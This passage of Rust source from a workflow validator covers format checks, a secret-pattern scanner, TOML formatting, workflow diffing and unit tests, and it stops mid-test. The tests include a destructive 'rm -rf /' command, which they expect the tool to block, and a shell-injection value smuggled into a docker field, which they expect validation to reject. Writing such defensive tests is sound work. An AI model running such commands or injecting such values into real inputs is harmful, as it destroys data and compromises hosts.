        && let Some(fmt_ver) = wf.get("format_version").and_then(|v| v.as_str())
        && !check_format_version(fmt_ver)
    {
        diagnostics.push(Diagnostic {
            severity: Severity::Warning,
            message: format!(
                "format_version '{}' is newer than supported version '{}'",
                fmt_ver, FORMAT_VERSION
            ),
            rule: None,
            code: "S007".to_string(),
            suggestion: Some(format!(
                "use format_version = \"{}\" or upgrade oxo-flow",
                FORMAT_VERSION
            )),
            coercion_rule: None,
        });
    }

    let valid = !diagnostics.iter().any(|d| d.severity == Severity::Error);
    ValidationResult {
        valid,
        diagnostics,
        format_version: FORMAT_VERSION.to_string(),
    }
}

/// Check format version compatibility.
pub fn check_format_version(version: &str) -> bool {
    version == FORMAT_VERSION || version.starts_with("1.")
}

/// Scan text for common secret patterns (API keys, passwords, tokens).
///
/// Returns a list of warnings for any potential secrets found.
#[must_use]
pub fn scan_for_secrets(text: &str) -> Vec<Diagnostic> {
    // Key-shaped patterns are anchored and require a credential body: the
    // bare `sk-` substring test flagged `task-list` / `disk-usage` as
    // Stripe keys on every lint (issue #324 finding 3), and a token
    // pattern with no body is not evidence of a secret. The word patterns
    // stay substring tests — they name a credential by itself.
    static TOKEN_PATTERNS: LazyLock<Vec<(Regex, &'static str, &'static str)>> =
        LazyLock::new(|| {
            [
                (r"\bakia[0-9a-z]{12,}", "AKIA", "Possible AWS Access Key"),
                (
                    r"\bsk-[a-z0-9_-]{8,}",
                    "sk-",
                    "Possible Stripe/OpenAI secret key",
                ),
                (
                    r"\bghp_[a-z0-9]{8,}",
                    "ghp_",
                    "Possible GitHub personal access token",
                ),
                (
                    r"\bglpat-[a-z0-9_-]{8,}",
                    "glpat-",
                    "Possible GitLab personal access token",
                ),
            ]
            .into_iter()
            .map(|(pattern, display, description)| {
                (
                    Regex::new(pattern).expect("valid secret pattern"),
                    display,
                    description,
                )
            })
            .collect()
        });
    static WORD_PATTERNS: [(&str, &str); 5] = [
        ("password", "Possible password in configuration"),
        ("secret", "Possible secret in configuration"),
        ("api_key", "Possible API key in configuration"),
        ("access_token", "Possible access token in configuration"),
        ("private_key", "Possible private key in configuration"),
    ];

    // One lowercase pass for the whole scan (it ran per pattern before).
    let lower = text.to_lowercase();
    let mut diagnostics = Vec::new();
    let mut push = |pattern: &str, description: &str| {
        diagnostics.push(Diagnostic {
            code: "S008".to_string(),
            severity: Severity::Warning,
            message: format!("{}: found pattern matching '{}'", description, pattern),
            rule: None,
            suggestion: Some(
                "Remove secrets from workflow files and use environment variables instead"
                    .to_string(),
            ),
            coercion_rule: None,
        });
    };
    for (re, display, description) in TOKEN_PATTERNS.iter() {
        if re.is_match(&lower) {
            push(display, description);
        }
    }
    for (pattern, description) in WORD_PATTERNS {
        if lower.contains(pattern) {
            push(pattern, description);
        }
    }
    diagnostics
}

/// Format a workflow configuration into canonical .oxoflow TOML string.
///
/// Produces a consistently formatted output suitable for version control.
pub fn format_workflow(config: &WorkflowConfig) -> String {
    // Use serde serialization for complete roundtrip fidelity.
    // This preserves ALL sections (pairs, sample_groups, includes, env_groups,
    // resource_budget, plugins, citation, etc.) and correctly escapes
    // strings containing special characters (quotes, newlines).
    //
    // Determinism: `WorkflowConfig` contains HashMap fields (config,
    // metadata, interpreter_map, …) whose iteration order is process-random,
    // so serializing the struct directly yields a different key order on
    // every run. Roundtripping through `toml::Value` first sorts every map
    // (toml's Map is BTreeMap-backed), making the output — and the `format
    // --check` gate built on it — stable across processes. This mirrors
    // `canonical_toml_map` in config_impact.rs, which sorts maps for the
    // same reason when hashing fingerprints.
    // Round-trip convergence: the parser ALWAYS injects
    // `config.paired_pairs_list` / `config.paired_pairs_count` at parse time
    // (config/parse.rs, issue #881) so `when = "config.paired_pairs_count > 0"`
    // conditions work. They are fully re-derivable from `[[pairs]]`, so
    // serializing them emits keys the user never wrote — `format` would then
    // never converge with `format --check` (format → --check still exits 1).
    // Strip exactly these two keys before serialization. Deliberately NOT
    // reusing the wider `is_engine_injected_key_with` list (config_impact.rs):
    // `samples_list` / `pairs_list` are only injected when the corresponding
    // section is non-empty, but a user may also declare them directly with
    // entries that exist nowhere else — stripping those would lose data on
    // round-trip.
    match toml::Value::try_from(config) {
        Ok(mut value) => {
            if let Some(cfg) = value.get_mut("config").and_then(|v| v.as_table_mut()) {
                cfg.remove("paired_pairs_list");
                cfg.remove("paired_pairs_count");
            }
            toml::to_string_pretty(&value).unwrap_or_else(|e| {
                format!(
                    "# Serialization error: {}\n# Falling back to inline format\n{}",
                    e,
                    toml::to_string(&value).unwrap_or_default()
                )
            })
        }
        // Value conversion only fails if the struct itself is not
        // serializable (should not happen); fall back to direct serialization.
        Err(_) => toml::to_string_pretty(config).unwrap_or_else(|e| {
            format!(
                "# Serialization error: {}\n# Falling back to inline format\n{}",
                e,
                toml::to_string(config).unwrap_or_default()
            )
        }),
    }
}

/// A single difference between two workflow configurations.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WorkflowDiff {
    /// Category of the change.
    pub category: String,
    /// Human-readable description of the difference.
    pub description: String,
}

/// Compare two workflow configurations and return a list of differences.
///
/// This is useful for reviewing changes between workflow versions or
/// comparing variants of a pipeline.
#[must_use]
pub fn diff_workflows(a: &WorkflowConfig, b: &WorkflowConfig) -> Vec<WorkflowDiff> {
    let mut diffs = Vec::new();

    // Compare metadata
    if a.workflow.name != b.workflow.name {
        diffs.push(WorkflowDiff {
            category: "workflow".to_string(),
            description: format!(
                "name changed: \"{}\" → \"{}\"",
                a.workflow.name, b.workflow.name
            ),
        });
    }
    if a.workflow.version != b.workflow.version {
        diffs.push(WorkflowDiff {
            category: "workflow".to_string(),
            description: format!(
                "version changed: \"{}\" → \"{}\"",
                a.workflow.version, b.workflow.version
            ),
        });
    }
    if a.workflow.description != b.workflow.description {
        diffs.push(WorkflowDiff {
            category: "workflow".to_string(),
            description: format!(
                "description changed: {:?} → {:?}",
                a.workflow.description, b.workflow.description
            ),
        });
    }

    // Compare rules
    let a_names: std::collections::HashSet<&str> =
        a.rules.iter().map(|r| r.name.as_str()).collect();
    let b_names: std::collections::HashSet<&str> =
        b.rules.iter().map(|r| r.name.as_str()).collect();

    // HashSet iteration order is process-random: collect and sort so two
    // diff runs on the same pair of workflows print identical output.
    let mut removed: Vec<&str> = a_names.difference(&b_names).copied().collect();
    removed.sort_unstable();
    for name in removed {
        diffs.push(WorkflowDiff {
            category: "rules".to_string(),
            description: format!("rule removed: \"{}\"", name),
        });
    }
    let mut added: Vec<&str> = b_names.difference(&a_names).copied().collect();
    added.sort_unstable();
    for name in added {
        diffs.push(WorkflowDiff {
            category: "rules".to_string(),
            description: format!("rule added: \"{}\"", name),
        });
    }

    // Compare common rules
    for a_rule in &a.rules {
        if let Some(b_rule) = b.rules.iter().find(|r| r.name == a_rule.name) {
            let rule_name = &a_rule.name;
            if a_rule.input != b_rule.input {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!("rule \"{}\": input changed", rule_name),
                });
            }
            if a_rule.output != b_rule.output {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!("rule \"{}\": output changed", rule_name),
                });
            }
            if a_rule.shell != b_rule.shell {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!("rule \"{}\": shell command changed", rule_name),
                });
            }
            if a_rule.script != b_rule.script {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!("rule \"{}\": script changed", rule_name),
                });
            }
            if a_rule.effective_threads() != b_rule.effective_threads() {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!(
                        "rule \"{}\": threads changed: {} → {}",
                        rule_name,
                        a_rule.effective_threads(),
                        b_rule.effective_threads()
                    ),
                });
            }
            if a_rule.effective_memory() != b_rule.effective_memory() {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!(
                        "rule \"{}\": memory changed: {:?} → {:?}",
                        rule_name,
                        a_rule.effective_memory(),
                        b_rule.effective_memory()
                    ),
                });
            }
            if a_rule.environment != b_rule.environment {
                diffs.push(WorkflowDiff {
                    category: "rules".to_string(),
                    description: format!("rule \"{}\": environment changed", rule_name),
                });
            }
        }
    }

    // Compare config variables
    for (key, val) in &a.config {
        match b.config.get(key) {
            Option::None => {
                diffs.push(WorkflowDiff {
                    category: "config".to_string(),
                    description: format!("config variable removed: \"{}\"", key),
                });
            }
            Some(bval) if val != bval => {
                diffs.push(WorkflowDiff {
                    category: "config".to_string(),
                    description: format!("config variable changed: \"{}\"", key),
                });
            }
            _ => {}
        }
    }
    for key in b.config.keys() {
        if !a.config.contains_key(key) {
            diffs.push(WorkflowDiff {
                category: "config".to_string(),
                description: format!("config variable added: \"{}\"", key),
            });
        }
    }

    // Compare defaults (threads/memory/environment) — silently ignoring
    // these changes hides meaningful workflow modifications.
    if a.defaults.threads != b.defaults.threads {
        diffs.push(WorkflowDiff {
            category: "defaults".to_string(),
            description: format!(
                "defaults threads changed: {:?} → {:?}",
                a.defaults.threads, b.defaults.threads
            ),
        });
    }
    if a.defaults.memory != b.defaults.memory {
        diffs.push(WorkflowDiff {
            category: "defaults".to_string(),
            description: format!(
                "defaults memory changed: {:?} → {:?}",
                a.defaults.memory, b.defaults.memory
            ),
        });
    }
    if a.defaults.environment != b.defaults.environment {
        diffs.push(WorkflowDiff {
            category: "defaults".to_string(),
            description: "defaults environment changed".to_string(),
        });
    }

    // Compare pairs by keyed membership — a swapped experiment/control or a
    // replaced pair with the same count is still a meaningful change, which
    // a count-only comparison would hide.
    fn keyed_pairs(wf: &WorkflowConfig) -> Vec<(String, String, Option<String>, Option<String>)> {
        let mut out: Vec<_> = wf
            .pairs
            .iter()
            .map(|p| {
                (
                    p.pair_id.clone(),
                    p.experiment.clone(),
                    p.control.clone(),
                    p.experiment_type.clone(),
                )
            })
            .collect();
        out.sort();
        out
    }
    let a_pairs = keyed_pairs(a);
    let b_pairs = keyed_pairs(b);
    if a_pairs != b_pairs {
        diffs.push(WorkflowDiff {
            category: "pairs".to_string(),
            description: format!("pairs changed: {:?} → {:?}", a_pairs, b_pairs),
        });
    }

    // Sample groups compared by full (sorted) membership, not just counts.
    fn keyed_groups(wf: &WorkflowConfig) -> Vec<(String, Vec<String>)> {
        let mut out: Vec<_> = wf
            .sample_groups
            .iter()
            .map(|g| {
                let mut samples = g.samples.clone();
                samples.sort();
                (g.name.clone(), samples)
            })
            .collect();
        out.sort();
        out
    }
    let a_groups = keyed_groups(a);
    let b_groups = keyed_groups(b);
    if a_groups != b_groups {
        diffs.push(WorkflowDiff {
            category: "sample_groups".to_string(),
            description: format!("sample groups changed: {:?} → {:?}", a_groups, b_groups),
        });
    }

    diffs
}

#[cfg(test)]
mod tests {
    #[test]
    fn shell_blocking_pattern_detects_e011_only() {
        assert!(shell_blocking_pattern("rm -rf /").is_some());
        assert!(shell_blocking_pattern("rm -rf ~").is_some());
        assert!(shell_blocking_pattern("rm -rf safe_dir").is_none());
        assert!(shell_blocking_pattern("echo hello").is_none());
    }

    use super::*;

    fn sample_workflow() -> &'static str {
        r#"
            [workflow]
            name = "test-pipeline"
            version = "1.0.0"
            description = "A test pipeline"
            author = "Test Author"

            [config]
            reference = "/path/to/ref.fa"

            [defaults]
            threads = 4
            memory = "8G"

            [[rules]]
            name = "step1"
            description = "First step"
            input = ["raw/{sample}.fastq.gz"]
            output = ["trimmed/{sample}.fastq.gz"]
            threads = 8
            memory = "16G"
            shell = "fastp -i {input} -o {output}"

            [rules.environment]
            conda = "envs/fastp.yaml"

            [[rules]]
            name = "step2"
            description = "Second step"
            input = ["trimmed/{sample}.fastq.gz"]
            output = ["aligned/{sample}.bam"]
            threads = 16
            memory = "32G"
            shell = "bwa mem -t {threads} {config.reference} {input} | samtools sort -o {output}"

            [rules.environment]
            docker = "biocontainers/bwa:0.7.17"
        "#
    }

    #[test]
    fn validate_valid_workflow() {
        let config = WorkflowConfig::parse(sample_workflow()).unwrap();
        let result = validate_format(&config);
        assert!(result.valid);
        assert!(!result.has_errors());
    }

    #[test]
    fn validate_empty_workflow_name() {
        let toml = r#"
            [workflow]
            name = ""
            version = "1.0.0"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E001"));
    }

    #[test]
    fn validate_invalid_memory() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            memory = "invalid"
            shell = "echo hello"
        "#;
        // #523: field formats are validated hard on the run path — parse
        // rejects the value before the diagnostic layer ever sees it. The
        // E004 check remains as defense-in-depth for programmatically
        // constructed configs.
        let err = WorkflowConfig::parse(toml).unwrap_err();
        assert!(
            err.to_string().contains("invalid memory format"),
            "invalid memory must be rejected: {err}"
        );
    }

    #[test]
    fn validate_undefined_config_ref() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo {config.nonexistent}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E005"));
    }

    #[test]
    fn e005_skips_config_text_inside_regex_extract_pattern() {
        // Issue #312: `config.<key>` text inside a quoted regex pattern is
        // a string literal (matching a settings dump), not a reference.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            when = "regex_extract('settings.log', 'config.min_reads = (\\d+)', 1) > 0"
            shell = "echo hi"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.errors().iter().all(|d| d.code != "E005"),
            "quoted pattern text must not trigger E005: {:?}",
            result.errors()
        );
    }

    #[test]
    fn w030_flags_malformed_regex_extract_calls() {
        // Issue #312: silent always-false gates must be loud authoring
        // errors — wrong arity, non-numeric group, uncompilable pattern.
        let base = r#"
            [workflow]
            name = "test"

            [config]
            min_reads = 5

            [[rules]]
            name = "{name}"
            output = ["out.txt"]
            when = "{when}"
            shell = "echo hi"
        "#;
        for (name, when, expect_w030) in [
            (
                "ok",
                r#"regex_extract('f.txt', '(\\d+) \\+ \\d+ mapped', 1) > config.min_reads"#,
                false,
            ),
            ("arity", r#"regex_extract('f.txt', 'p', 1, 'x') > 0"#, true),
            (
                "bad_group",
                r#"regex_extract('f.txt', '(\\d+)', 'x') > 0"#,
                true,
            ),
            (
                "bad_pattern",
                r#"regex_extract('f.txt', '(\\d+', 1) > 0"#,
                true,
            ),
        ] {
            let toml = base.replace("{name}", name).replace("{when}", when);
            let config = WorkflowConfig::parse(&toml).unwrap();
            let result = validate_format(&config);
            let has_w030 = result.warnings().iter().any(|d| d.code == "W030");
            assert_eq!(has_w030, expect_w030, "{name}: {when}");
        }
    }

    #[test]
    fn validate_rejects_injection_in_docker_spec() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "r1"
            output = ["o.txt"]
            shell = "echo hi > {output[0]}"

            [rules.environment]
            docker = "alpine ; touch HOSTPWN ; echo x"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            !result.valid,
            "E016 must reject shell metacharacters in environment.docker"
        );
        assert!(result.errors().iter().any(|d| d.code == "E016"));
    }

    #[test]
    fn validate_rejects_uncompilable_wildcard_constraint() {
        // E020: an invalid regex in [wildcard_constraints] must fail
        // validate. Parse ALREADY rejects such entries for TOML-loaded
        // configs (`WorkflowConfig::validate`, the same gate since the
        // constraint loop was introduced), so this test constructs the
        // config programmatically — the path E020 exists for, mirroring
        // the E004 defense-in-depth rationale for configs built by code
        // rather than parsed from disk. `[z-a]+` is the canonical
        // impossible range — the regex crate rejects it.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "r1"
            input = ["data/{sample}.txt"]
            output = ["out/{sample}.txt"]
            shell = "cp {input} {output}"
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        config
            .wildcard_constraints
            .insert("sample".to_string(), "[z-a]+".to_string());
        let result = validate_format(&config);
        assert!(!result.valid, "E020 must fail validation");
        let errs = result.errors();
        let err = errs
            .iter()
            .find(|d| d.code == "E020")
            .expect("E020 diagnostic for uncompilable constraint");
        assert!(
            err.message
                .contains("invalid regex constraint '[z-a]+' for wildcard 'sample'"),
            "E020 message must carry the shared run-time error shape, got: {}",
            err.message
        );
        assert!(err.rule.is_none(), "constraint errors are workflow-level");
    }

    #[test]
    fn validate_accepts_valid_wildcard_constraints() {
        let toml = r#"
            [workflow]
            name = "test"

            [wildcard_constraints]
            sample = "[A-Z0-9]+"
            read = "[12]"

            [[rules]]
            name = "r1"
            input = ["data/{sample}.txt"]
            output = ["out/{sample}.txt"]
            shell = "cp {input} {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            !result.errors().iter().any(|d| d.code == "E020"),
            "valid constraints must not trip E020"
        );
    }

    #[test]
    fn validate_rejects_inline_wildcard_constraint_syntax() {
        // E021: a Snakemake-style inline constraint `{sample:[A-Z]+}` in an
        // input/output pattern is never parsed as a wildcard by the engine
        // (grammar is `{name}` only), so it stays literal brace text and the
        // tool fails on a path that looks valid. Validation must catch it up
        // front and point at [wildcard_constraints].
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "r1"
            input = ["data/{sample:[A-Z]+}.txt"]
            output = ["out/{sample:[A-Z]+}.txt"]
            shell = "cp {input} {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid, "E021 must fail validation");
        let err = result
            .errors()
            .iter()
            .find(|d| d.code == "E021")
            .cloned()
            .expect("inline wildcard constraint must surface as E021");
        assert!(
            err.message.contains("'sample'"),
            "E021 message must name the offending wildcard, got: {}",
            err.message
        );
        assert_eq!(err.rule.as_deref(), Some("r1"), "E021 is rule-level");
    }

    #[test]
    fn validate_accepts_plain_wildcards_without_inline_constraints() {
        let toml = r#"
            [workflow]
            name = "test"

            [wildcard_constraints]
            sample = "[A-Z0-9]+"

            [[rules]]
            name = "r1"
            input = ["data/{sample}.txt"]
            output = ["out/{sample}.txt"]
            shell = "cp {input} {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            !result.errors().iter().any(|d| d.code == "E021"),
            "plain {{name}} wildcards must not trip E021"
        );
    }

    #[test]
    fn validate_checkpoint_without_manifest_is_error() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover"
            output = ["d.done"]
            shell = "true"
            checkpoint = true
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        // Warning, not error: pre-v0.12 workflows carry checkpoint=true
        // without a manifest and must keep validating through the upgrade.
        assert!(result.warnings().iter().any(|d| d.code == "E013"));
        assert!(!result.errors().iter().any(|d| d.code == "E013"));
    }

    #[test]
    fn validate_checkpoint_with_sample_wildcard_is_error() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover"
            output = ["d.done"]
            shell = "touch d_{sample}.done"
            checkpoint = true
            checkpoint_manifest = "d.toml"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.errors().iter().any(|d| d.code == "E014"));
    }

    #[test]
    fn e003_accepts_pair_and_group_metadata_wildcards() {
        // #530: the exemption vocabulary must match expand.rs's binding —
        // a metadata-column wildcard in an output is legal, not an E003
        // error.
        let toml = r#"
            [workflow]
            name = "test"

            [[pairs]]
            pair_id = "pair1"
            control = "C1"
            experiment = "T1"
            metadata = { batch = "b1" }

            [[rules]]
            name = "qc"
            input = ["in.fastq"]
            output = ["qc/{batch}/{pair_id}.html"]
            shell = "echo qc > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.errors().iter().all(|d| d.code != "E003"),
            "pair metadata wildcard must be exempt: {:?}",
            result
                .errors()
                .iter()
                .map(|d| (&d.code, &d.message))
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn e005_scans_log_benchmark_output_pattern_and_hooks() {
        // #529: the runtime config-expands log/benchmark/output_pattern and
        // the pre_exec/on_success/on_failure hooks — a typo'd key there
        // used to silently expand to literal placeholder text.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            known = "x"

            [[rules]]
            name = "gen"
            output = ["out.txt"]
            shell = "echo hi > {output}"
            log = "logs/{config.undefined_log}.log"
            benchmark = "bench/{config.undefined_bench}.json"
            output_pattern = "chunks/{config.undefined_pattern}/*.txt"
            pre_exec = "echo {config.undefined_pre}"
            on_success = "echo {config.undefined_success}"
            on_failure = "echo {config.undefined_failure}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let rule = &config.rules[0];
        let diags = undefined_config_refs(rule, &config);
        let messages: Vec<&str> = diags
            .iter()
            .filter(|d| d.code == "E005")
            .map(|d| d.message.as_str())
            .collect();
        for key in [
            "undefined_log",
            "undefined_bench",
            "undefined_pattern",
            "undefined_pre",
            "undefined_success",
            "undefined_failure",
        ] {
            assert!(
                messages.iter().any(|m| m.contains(key)),
                "E005 must cover '{key}': {messages:?}"
            );
        }
    }

    #[test]
    fn e014_catches_when_only_checkpoint_fanout() {
        // #529: a checkpoint rule whose per-sample fan-out is expressed
        // only in `when` (no {sample} in shell/input/output) used to
        // escape E014 and re-expand unboundedly on resume.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover"
            output = ["d.done"]
            shell = "touch d.done"
            when = "{sample} != ''"
            checkpoint = true
            checkpoint_manifest = "d.toml"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.errors().iter().any(|d| d.code == "E014"),
            "when-only fan-out must trigger E014"
        );
    }

    #[test]
    fn w024_warns_on_literal_wildcards_in_log_and_benchmark() {
        // #529: log/benchmark are not fan-out trigger fields — a literal
        // {sample} there renders as a literal path with exit 0. The
        // warning used to fire only mid-run.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "once"
            output = ["report.txt"]
            shell = "echo hi > {output}"
            log = "logs/{sample}.log"
            benchmark = "bench/{sample}.json"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = lint_format(&config, None);
        assert!(
            result
                .iter()
                .any(|d| d.code == "W024" && d.message.contains("{sample}")),
            "W024 must cover the log field: {:?}",
            result.iter().map(|d| &d.code).collect::<Vec<_>>()
        );
    }

    #[test]
    fn validate_checkpoint_with_manifest_passes() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "discover"
            output = ["d.done"]
            shell = "true"
            checkpoint = true
            checkpoint_manifest = "d.toml"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result
                .errors()
                .iter()
                .all(|d| d.code != "E013" && d.code != "E014")
        );
    }

    #[test]
    fn validate_wildcard_consistency() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            input = ["{sample}.fastq"]
            output = ["{sample}_{unknown}.bam"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        assert!(result.errors().iter().any(|d| d.code == "E003"));
    }

    #[test]
    fn validate_wildcard_consistency_exempts_values_tables() {
        // The documented [[values]] fan-out pattern: the parameter
        // wildcard appears in outputs and shells WITHOUT an input
        // counterpart — it must not trigger E003.
        let toml = r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[values]]
            name = "assembler"
            values = ["spades", "megahit"]

            [[rules]]
            name = "assemble"
            input = ["reads/{sample}.fq"]
            output = ["assemblies/{assembler}/{sample}/contigs.fa"]
            shell = "{assembler} -o {output} {input}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.errors().iter().all(|d| d.code != "E003"),
            "values-declared wildcards must be E003-exempt: {:?}",
            result.errors()
        );
    }

    #[test]
    fn e022_flags_empty_shell_workflow() {
        // Issue #1040: `import` used to emit `shell = ""` when it dropped a
        // Nextflow `script:` block. E002 treats `Some("")` as command-bearing,
        // so validate passed and the tool never ran. E022 must be a hard error.
        let toml = r#"
            [workflow]
            name = "imported"

            [[rules]]
            name = "count"
            input = ["data/{sample}.txt"]
            output = ["data/{sample}.txt.count"]
            shell = ""
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(!result.valid);
        let errors: Vec<&Diagnostic> = result.errors();
        assert!(
            errors.iter().any(|d| d.code == "E022"),
            "empty shell must be E022: {:?}",
            errors.iter().map(|d| &d.code).collect::<Vec<_>>()
        );
    }

    #[test]
    fn e022_flags_missing_shell_without_outputs() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "noop"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(result.errors().iter().any(|d| d.code == "E022"));
    }

    #[test]
    fn e022_does_not_flag_transform_rules() {
        // Transform rules carry their command in transform.map/combine and are
        // legal without a top-level shell (examples/gallery/10_transform_operator).
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            chromosomes = ["chr1"]

            [[rules]]
            name = "call"
            input = ["aligned/sample.bam"]
            output = ["variants/sample.vcf"]

            [rules.transform.split]
            by = "chr"
            values_from = "config.chromosomes"

            [rules.transform]
            map = "caller {input} {chr} {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.errors().iter().all(|d| d.code != "E022"),
            "transform rules must be exempt: {:?}",
            result.errors()
        );
    }

    #[test]
    fn w040_warns_on_empty_shell() {
        let toml = r#"
            [workflow]
            name = "imported"

            [[rules]]
            name = "count"
            input = ["data/{sample}.txt"]
            output = ["data/{sample}.txt.count"]
            shell = ""
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics
                .iter()
                .any(|d| d.code == "W040" && d.severity == Severity::Warning),
            "lint must warn W040: {:?}",
            diagnostics.iter().map(|d| &d.code).collect::<Vec<_>>()
        );
    }

    #[test]
    fn validate_wildcard_consistency_exempts_input_groups() {
        // input_groups rules (issue #227 items 3-4): the pattern wildcards
        // and the group key are bound at fan-out, so outputs may reference
        // them without an `input` counterpart — group_by = "meta.antibody"
        // binds the column name like a scatter variable.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "consensus"
            input_groups = [
                { pattern = "peaks/{sample}_peaks.broadPeak", group_by = "meta.antibody" }
            ]
            output = ["consensus/{antibody}/{antibody}.peaks.bed"]
            shell = "echo {input} > {output}"

            [[rules]]
            name = "consensus_pattern_key"
            input_groups = [
                { pattern = "consensus/{antibody}/{antibody}.peaks.bed", group_by = "{antibody}" }
            ]
            output = ["counts/{antibody}.txt"]
            shell = "wc -l {input[0]} > {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.errors().iter().all(|d| d.code != "E003"),
            "input_groups-bound wildcards must be E003-exempt: {:?}",
            result.errors()
        );
    }

    #[test]
    fn lint_missing_descriptions() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W001"));
        assert!(diagnostics.iter().any(|d| d.code == "W003"));
    }

    #[test]
    fn lint_high_threads_no_memory() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "step1"
            threads = 16
            output = ["out.txt"]
            shell = "echo hello"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(diagnostics.iter().any(|d| d.code == "W005"));
    }

    #[test]
    fn lint_undeclared_sample_wildcard_fires_w024() {
        // Issue #142 H3: `{sample}` with no sample_pattern / [[pairs]] /
        // [[sample_groups]] stays literal at run time — the lint must say
        // so instead of passing silently.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gen"
            input = ["in_{sample}.txt"]
            output = ["out_{sample}.txt"]
            shell = "cp {input[0]} {output[0]}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w024: Vec<&Diagnostic> = diagnostics.iter().filter(|d| d.code == "W024").collect();
        assert_eq!(
            w024.len(),
            1,
            "one W024 for {{sample}}, got: {diagnostics:?}"
        );
        assert!(w024[0].message.contains("sample"));
        assert_eq!(w024[0].severity, Severity::Warning);
        assert_eq!(w024[0].rule.as_deref(), Some("gen"));
        assert!(w024[0].suggestion.is_some());
    }

    #[test]
    fn w024_output_surface_names_the_hard_failure_and_config_typo_hint() {
        // Issue #1463 F4: `{outdir}` with no declared wildcard source but a
        // [config] key of that name is the classic missing-`config.` typo.
        // The output surface is a pre-spawn hard failure, so the warning
        // must say that — not promise a literal filename with exit 0.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            outdir = "out"

            [[rules]]
            name = "probe"
            shell = "echo hi > {outdir}/probe.txt"
            output = ["{outdir}/probe.txt"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w024: Vec<&Diagnostic> = diagnostics.iter().filter(|d| d.code == "W024").collect();
        assert_eq!(w024.len(), 1, "one W024 for {{outdir}}: {diagnostics:?}");
        assert!(
            w024[0].message.contains("output path")
                && w024[0].message.contains("rejects before spawning"),
            "output-surface wording must name the hard failure: {}",
            w024[0].message
        );
        let suggestion = w024[0].suggestion.as_deref().unwrap_or_default();
        assert!(
